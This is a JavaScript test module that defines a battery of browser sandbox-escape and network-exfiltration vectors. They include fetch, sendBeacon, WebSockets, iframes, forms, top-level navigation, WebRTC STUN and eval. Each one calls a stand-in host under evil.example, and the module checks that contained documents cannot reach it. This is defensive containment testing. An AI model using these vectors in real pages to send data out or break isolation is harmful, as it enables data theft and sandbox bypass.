// SPDX-FileCopyrightText: 2026 Skylled / Kyle Bradshaw
// SPDX-License-Identifier: Apache-2.0

/**
 * The escape battery: every way we know for a document's script to reach the
 * network or another browsing context. ONE source, run twice — inside a scripted
 * document (must reach nothing) and on a page the canary serves with no CSP and
 * no sandbox (must reach the canary, or the check proves nothing).
 *
 * Each vector talks to its OWN hostname, `<prefix>-<vector>.evil.example`, so
 * the canary says exactly which one got out.
 *
 *   IN_PLACE  leave the document running; all fired by one click.
 *   LEAVING   may replace the document or the tab, so each gets a fresh page
 *             and its own button.
 *   EVALS     string-to-code; no network, the outcome is whether it executed.
 *
 * `control` is what the canary must see in the uncontained run:
 *   true  — something must arrive: a TLS ClientHello (it names the host), a
 *           request, or for WebRTC a STUN datagram;
 *   false — the engine doesn't do this unprompted in a headless run, so the
 *           absence of a hit in the frame is weak evidence (stated in output).
 *
 * Sources are plain ES5-ish strings: they are stored through the sanitizer and
 * must not contain `</script`.
 */

const EVIL_HOST = "evil.example";

export const IN_PLACE = {
  fetch: { control: true, src: "return fetch(U).then(ok, no);" },
  "fetch-nocors": { control: true, src: "return fetch(U, { mode: 'no-cors', method: 'POST', body: 'x', keepalive: true }).then(ok, no);" },
  xhr: { control: true, src: "return new Promise(function (r) { var x = new XMLHttpRequest(); x.onload = function () { r('reached'); }; x.onerror = function () { r('error'); }; x.open('GET', U); x.send(); });" },
  websocket: { control: true, src: "new WebSocket(U.replace('https:', 'wss:'));" },
  eventsource: { control: true, src: "new EventSource(U);" },
  beacon: { control: true, src: "return 'returned ' + navigator.sendBeacon(U, 'x');" },
  webtransport: { control: false, src: "new WebTransport(U).ready.catch(function () {});" },
  img: { control: true, src: "new Image().src = U + 'a.png';" },
  "css-background": { control: true, src: "var d = add('div'); d.style.cssText = 'width:9px;height:9px;background:url(' + U + 'b.png)';" },
  "css-import": { control: true, src: "add('style').textContent = '@import url(' + U + 'c.css);';" },
  "css-font": { control: true, src: "add('style').textContent = '@font-face{font-family:zz;src:url(' + U + 'f.woff2)}'; var d = add('p'); d.style.fontFamily = 'zz'; d.textContent = 'zz';" },
  stylesheet: { control: true, src: "link('stylesheet', U + 's.css');" },
  prefetch: { control: true, src: "link('prefetch', U + 'p.html');" },
  preload: { control: true, src: "link('preload', U + 'p.js').as = 'script';" },
  modulepreload: { control: true, src: "link('modulepreload', U + 'm.js');" },
  prerender: { control: false, src: "link('prerender', U);" },
  icon: { control: false, src: "link('icon', U + 'i.png');" },
  manifest: { control: false, src: "link('manifest', U + 'm.json');" },
  "speculation-rules": { control: false, src: "var s = document.createElement('script'); s.type = 'speculationrules'; s.textContent = JSON.stringify({ prefetch: [{ source: 'list', urls: [U], eagerness: 'immediate' }] }); document.head.appendChild(s);" },
  "script-src": { control: true, src: "var s = document.createElement('script'); s.src = U + 'x.js'; document.head.appendChild(s);" },
  "import-dynamic": { control: true, src: "return import(U + 'd.js').then(ok, no);" },
  "script-module": { control: true, src: "var s = document.createElement('script'); s.type = 'module'; s.textContent = 'import ' + JSON.stringify(U + 'n.js') + ';'; document.head.appendChild(s);" },
  "worker-blob": { control: true, src: "new Worker(URL.createObjectURL(new Blob(['fetch(' + JSON.stringify(U) + ',{mode:\"no-cors\"})'], { type: 'text/javascript' })));" },
  "sharedworker-blob": { control: false, src: "new SharedWorker(URL.createObjectURL(new Blob(['fetch(' + JSON.stringify(U) + ',{mode:\"no-cors\"})'], { type: 'text/javascript' })));" },
  serviceworker: { control: false, src: "return navigator.serviceWorker.register(location.pathname + '?sw').then(function () { return 'reached'; }, no);" },
  iframe: { control: true, src: "add('iframe').src = U;" },
  "iframe-srcdoc": { control: true, src: "add('iframe').srcdoc = '<img src=' + U + 'sd.png>';" },
  "iframe-blank-fetch": { control: true, src: "var f = add('iframe'); return f.contentWindow.fetch(U, { mode: 'no-cors' }).then(ok, no);" },
  "iframe-blank-img": { control: true, src: "var f = add('iframe'); var i = f.contentDocument.createElement('img'); i.src = U + 'bi.png'; f.contentDocument.body.appendChild(i);" },
  object: { control: true, src: "var o = add('object'); o.data = U + 'o.html'; o.type = 'text/html';" },
  embed: { control: true, src: "var e = add('embed'); e.type = 'text/html'; e.src = U + 'e.html';" },
  video: { control: true, src: "add('video').src = U + 'v.mp4';" },
  audio: { control: true, src: "var a = add('audio'); a.preload = 'auto'; a.src = U + 'a.mp3';" },
  "svg-image": { control: true, src: "var s = document.createElementNS('http://www.w3.org/2000/svg', 'svg'); var i = document.createElementNS('http://www.w3.org/2000/svg', 'image'); i.setAttribute('href', U + 'svg.png'); s.appendChild(i); document.body.appendChild(s);" },
  "form-blank": { control: true, src: "var f = add('form'); f.action = U; f.method = 'post'; f.target = '_blank'; f.submit();" },
  "window-open": { control: true, src: "var w = window.open(U); return w ? 'reached' : 'returned null';" },
  "anchor-blank": { control: true, src: "var a = add('a'); a.href = U; a.target = '_blank'; a.addEventListener('click', function (e) { e.stopPropagation(); }); a.click();" },
  "anchor-ping": { control: true, src: "var a = add('a'); a.href = '#ping'; a.ping = U; a.click();" },
  preconnect: { control: true, src: "link('preconnect', U);" },
  webrtc: { control: true, src: "var p = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:CANARY_PORT' }] }); p.createDataChannel('x'); return p.createOffer().then(function (o) { return p.setLocalDescription(o); }).then(function () { return 'gathering'; }, no);" },
  "webrtc-blank-iframe": { control: true, src: "var p = new (add('iframe').contentWindow.RTCPeerConnection)({ iceServers: [{ urls: 'stun:127.0.0.1:CANARY_PORT2' }] }); p.createDataChannel('x'); return p.createOffer().then(function (o) { return p.setLocalDescription(o); }).then(function () { return 'gathering'; }, no);" },
  "preconnect-blank-iframe": { control: true, src: "var d = add('iframe').contentDocument, l = d.createElement('link'); l.rel = 'preconnect'; l.href = U; d.head.appendChild(l);" },
};

export const LEAVING = {
  "self-location": { control: true, src: "location.href = U;" },
  "self-replace": { control: true, src: "location.replace(U);" },
  "self-anchor": { control: true, src: "var a = add('a'); a.href = U; a.addEventListener('click', function (e) { e.stopPropagation(); }); a.click();" },
  "self-form": { control: true, src: "var f = add('form'); f.action = U; f.submit();" },
  "self-anchor-download": { control: true, src: "var a = add('a'); a.href = U + 'dl.bin'; a.download = 'dl.bin'; a.addEventListener('click', function (e) { e.stopPropagation(); }); a.click();" },
  "self-meta-refresh": { control: true, src: "var m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=' + U; document.head.appendChild(m);" },
  "self-window-open": { control: true, src: "window.open(U, '_self');" },
  "self-data-url": { control: false, src: "location.href = 'data:text/html,<img src=' + U + '>';" },
  "self-blob-url": { control: true, src: "location.href = URL.createObjectURL(new Blob(['<img src=' + U + '>'], { type: 'text/html' }));" },
  "top-location": { control: true, src: "top.location.href = U;" },
  "top-replace": { control: true, src: "top.location.replace(U);" },
  "parent-location": { control: true, src: "parent.location = U;" },
  "top-anchor": { control: true, src: "var a = add('a'); a.href = U; a.target = '_top'; a.addEventListener('click', function (e) { e.stopPropagation(); }); a.click();" },
  "top-form": { control: true, src: "var f = add('form'); f.action = U; f.target = '_top'; f.submit();" },
  "top-window-open": { control: true, src: "window.open(U, '_top');" },
};

export const EVALS = {
  eval: "return (0, eval)('1 + 1') === 2 ? 'executed' : 'odd';",
  "new-function": "return new Function('return 2')() === 2 ? 'executed' : 'odd';",
  "timeout-string": "window.__t = 0; setTimeout('window.__t = 1', 0); return new Promise(function (r) { setTimeout(function () { r(window.__t === 1 ? 'executed' : 'did not run'); }, 100); });",
  "function-in-blank-iframe": "var f = add('iframe'); return f.contentWindow.Function('return 2')() === 2 ? 'executed' : 'odd';",
  wasm: "return WebAssembly.compile(new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0])).then(function () { return 'executed'; }, no);",
};

/** The battery's script text, for either environment. */
export function batterySource(prefix, canaryPort) {
  const fns = (group) =>
    Object.entries(group)
      .map(([name, v]) => `${JSON.stringify(name)}: function (U) { ${typeof v === "string" ? v : v.src} }`)
      .join(",\n");
  return `
function log(name, v) { console.log("@@" + name + " " + JSON.stringify(v)); }
function add(tag) { var e = document.createElement(tag); document.body.appendChild(e); return e; }
function link(rel, href) { var l = document.createElement("link"); l.rel = rel; l.href = href; document.head.appendChild(l); return l; }
function ok() { return "reached"; }
function no(e) { return "refused: " + (e && e.name || e); }
var VIOL = [];
document.addEventListener("securitypolicyviolation", function (e) { VIOL.push({ directive: e.effectiveDirective, uri: e.blockedURI, sample: e.sample }); });
var IN_PLACE = {${fns(IN_PLACE)}};
var LEAVING = {${fns(LEAVING)}};
var EVALS = {${fns(EVALS)}};
function host(name) { return "https://${prefix}-" + name + ".${EVIL_HOST}/"; }
function go(group, name) {
  try {
    var r = group[name](host(name));
    if (r && typeof r.then === "function") return r.then(function (v) { return [name, v]; }, function (e) { return [name, no(e)]; });
    return Promise.resolve([name, r === undefined ? "no error" : r]);
  } catch (e) { return Promise.resolve([name, "threw: " + e.name]); }
}
function runAll(group, mark) {
  Object.keys(group).forEach(function (n) { go(group, n).then(function (r) { log(mark, r); }); });
  setTimeout(function () { log(mark + "-done", VIOL); }, 3500);
}
`.replaceAll("CANARY_PORT2", String(canaryPort + 1)).replaceAll("CANARY_PORT", String(canaryPort));
}
